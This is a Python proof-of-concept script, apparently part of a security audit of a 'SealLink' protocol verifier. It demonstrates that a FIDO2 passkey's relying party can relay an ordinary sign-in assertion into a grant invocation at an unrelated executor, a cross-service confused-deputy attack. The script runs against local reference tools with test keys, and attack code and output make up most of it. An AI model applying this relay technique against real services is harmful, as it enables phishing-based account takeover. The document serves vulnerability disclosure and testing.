#!/usr/bin/env python3
"""
PoC NR-02 — Named FIDO2 recipients: `AuthEntry.rp_id` is never bound to the executor, so the
WebAuthn Relying Party of an enrolled passkey is a signing oracle for every grant addressed to
that owner by name, at every executor (cross-service relay / confused deputy).

Background
  * A FIDO2 `seallink-auth-entry/1` carries `rp_id`. For `seallink-auth-challenge/1` the spec binds
    it to the verifying service "to prevent relay phishing" (SPEC-03 §5 item 1: `rp_id` MUST match
    `expected_rp_id` or the parsed hostname of `service_id`, `AUTH_CHALLENGE_INVALID` otherwise).
    Consequently every FIDO2 AuthEntry is, by construction, scoped to ONE relying party `R`.
  * In WebAuthn the RP page chooses the 32-byte `challenge`. SealLink sets
    `challenge = base64url(H_tag(payload.type, JCS(payload)))`, and nothing in the assertion tells
    the user which SealLink object type is being signed.
  * For `recipient.mode = "name"` (SPEC-06 §1.2 / §4 Step 11a, also `seallink-session-open/1`) the
    verifier only checks `signatures.policy == (entry.alg, entry.key, entry.rp_id)`; there is no
    `expected_rp_id`, no `rp_id`-vs-executor rule and the grant cannot pin an `rp_id`
    (unlike `mode = "key"` / `"group"`, where the ISSUER pins it in the signed grant).

Attack
  `R` (its own web origin, any `*.R` sub-origin, or script injected there) asks the victim for an
  ordinary "sign in" assertion but passes `challenge = signing_digest(seallink-invocation/1)` for a
  grant held by the victim at an UNRELATED executor `id/mail-host-a`. The returned assertion is a
  valid `DeviceSignatureSet`; `R` invokes the grant (here even one demanding `min_presence = "uv"`).

Exit status: 0 iff the relay is admitted while the auth-challenge controls enforce the RP binding.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS = rm.GENESIS_MAIN
RP_ID = "partner-sso.example"                    # relying party the victim enrolled the passkey FOR
RP_ORIGIN = "https://login.partner-sso.example"  # page that runs navigator.credentials.get()
EXECUTOR_SERVICE = "mail.host-a.example"         # the executor's own HTTPS identity (unrelated to RP_ID)
VICTIM = "id/alice-acct-agent"


def _h32(label: str) -> str:
    return sl.sha256(f"poc-nr02:{label}".encode("utf-8")).hex()


def build() -> dict[str, Any]:
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    p256_sk = sl.deterministic_p256_privkey("poc-nr02-passkey")
    p256_pk = sl.p256_compressed_pubkey(p256_sk)

    seal_pol = {"kind": "key", "pk": sl.compressed_pubkey(sl.deterministic_privkey("poc-nr02-seal"))}
    seal_tx = _h32("auth-seal-tx")
    chain["txs"][seal_tx] = {
        "confirmed_height": 749900,
        "outputs": {"0": {"script_pubkey_hex": sl.compile_script_policy(seal_pol)[0].hex()}},
    }
    seal = {"script_policy": seal_pol, "txid": seal_tx, "vout": 0}
    ahead, aproofs = rm.make_salted_auth_set(
        VICTIM,
        [{"alg": "fido2-es256", "key": p256_pk, "label": "passkey-partner-sso", "presence": "uv", "rp_id": RP_ID, "seal": seal}],
        salt_prefix="poc-nr02",
    )
    vreg = chain["names"][VICTIM]["registration"]
    vpol = chain["names"][VICTIM]["updates"][-1]["owner_policy"]
    man = rm.bind_sets_manifest(chain, VICTIM, vpol, vreg, auth_head=ahead)
    man_h = sl.content_addr(man)

    # id/alice grants mail/read to the victim BY NAME, demanding the strongest presence level.
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["recipient"] = {"min_presence": "uv", "mode": "name", "name": VICTIM, "owner_policy": vpol, "registration": vreg}
    rm._reanchor_grant(fx, gp)
    fx["bundle"]["manifests"][man_h] = man
    fx["bundle"]["recipient_manifest"] = man
    fx["bundle"]["recipient_auth_proof"] = aproofs[0]
    return {"fx": fx, "p256_sk": p256_sk, "p256_pk": p256_pk, "aproof": aproofs[0], "man": man, "man_h": man_h}


def new_verifier() -> sv.Tier1Verifier:
    return sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        operator_min_depth=1,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=["core", "webauthn-fido2"],
    )


def webauthn_assertion(ctx: dict[str, Any], payload: dict[str, Any], origin: str) -> dict[str, Any]:
    """What the authenticator returns to the RP page: UP|UV assertion over an RP-chosen challenge."""
    return sl.sign_envelope(payload, [ctx["p256_sk"]], alg="fido2-es256", rp_id=RP_ID, origin=origin, fido2_flags=0x05)


def run_invocation(ctx: dict[str, Any], inv_env: dict[str, Any]) -> sv.VerifierResult:
    fx = ctx["fx"]
    return new_verifier().verify_invocation(
        inv_env,
        copy.deepcopy(fx["bundle"]),
        sv.ChainView(copy.deepcopy(fx["chain"])),
        sv.FencedJournal.from_dict({"journal_id": _h32("inv-journal")}),
        fx["executor_cfg"],
        actual_message_meta=fx["actual_message_meta"],
    )


def run_auth_challenge(ctx: dict[str, Any], service_id: str) -> sv.VerifierResult:
    fx = ctx["fx"]
    now = fx["chain"]["now"]
    nonce = _h32(f"auth-nonce:{service_id}")
    p = {
        "auth_alg": "fido2-es256",
        "auth_pubkey": ctx["p256_pk"],
        "expires_at": now + 60,
        "genesis": GENESIS,
        "issued_at": now - 10,
        "name": VICTIM,
        "network": "main",
        "nonce": nonce,
        "rp_id": RP_ID,
        "service_id": service_id,
        "type": "seallink-auth-challenge/1",
    }
    journal = sv.FencedJournal.from_dict({
        "journal_id": _h32(f"auth-journal:{service_id}"),
        "auth_nonces": {nonce: {"used": False, "service_id": service_id, "issued_at": now - 10, "expires_at": now + 60}},
    })
    return new_verifier().verify_auth_challenge(
        webauthn_assertion(ctx, p, RP_ORIGIN),
        sv.ChainView(copy.deepcopy(fx["chain"])),
        journal,
        service_id,
        {ctx["man_h"]: ctx["man"]},
        auth_proof=ctx["aproof"],
    )


def show(label: str, res: sv.VerifierResult, expect: str) -> bool:
    got = res.refusal_code or res.verdict
    ok = got == expect
    print(f"  [{'ok' if ok else '!!'}] {label:<84} -> {got}  (expected by this PoC: {expect})")
    return ok


def main() -> int:
    ctx = build()
    fx = ctx["fx"]
    inv_p = fx["invocation"]["payload"]
    ok = True

    print(f"passkey AuthEntry: alg=fido2-es256 presence=uv rp_id={RP_ID!r}; executor={inv_p['executor']['name']!r}")
    print("== Controls: seallink-auth-challenge/1 enforces the RP <-> service binding ==")
    ok &= show(f"auth-challenge at the passkey's own RP (service_id={RP_ID!r})", run_auth_challenge(ctx, RP_ID), "ADMIT")
    ok &= show(
        f"auth-challenge relayed to the executor's service (service_id={EXECUTOR_SERVICE!r})",
        run_auth_challenge(ctx, EXECUTOR_SERVICE),
        "AUTH_CHALLENGE_INVALID",
    )

    print("== Control: the invocation path does verify WebAuthn (wrong web origin is refused) ==")
    ok &= show(
        "invocation, assertion with clientData.origin = https://evil.example",
        run_invocation(ctx, webauthn_assertion(ctx, inv_p, "https://evil.example")),
        "WIRE_SIGNATURE",
    )

    print("== Attack: RP-origin page turns a routine passkey tap into a grant invocation elsewhere ==")
    relayed = webauthn_assertion(ctx, inv_p, RP_ORIGIN)  # challenge := signing_digest(seallink-invocation/1)
    r = run_invocation(ctx, relayed)
    hit = show(
        f"invocation at {inv_p['executor']['name']} signed under rp_id={RP_ID!r} (min_presence='uv' grant)",
        r,
        "ADMIT",
    )

    print()
    if ok and hit:
        print("VULNERABLE: an assertion minted under an unrelated relying party is accepted as the named")
        print("            recipient's signature; reservation journaled:", bool(r.journal_writes))
        return 0
    print("NOT REPRODUCED (a control or the attack step deviated)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
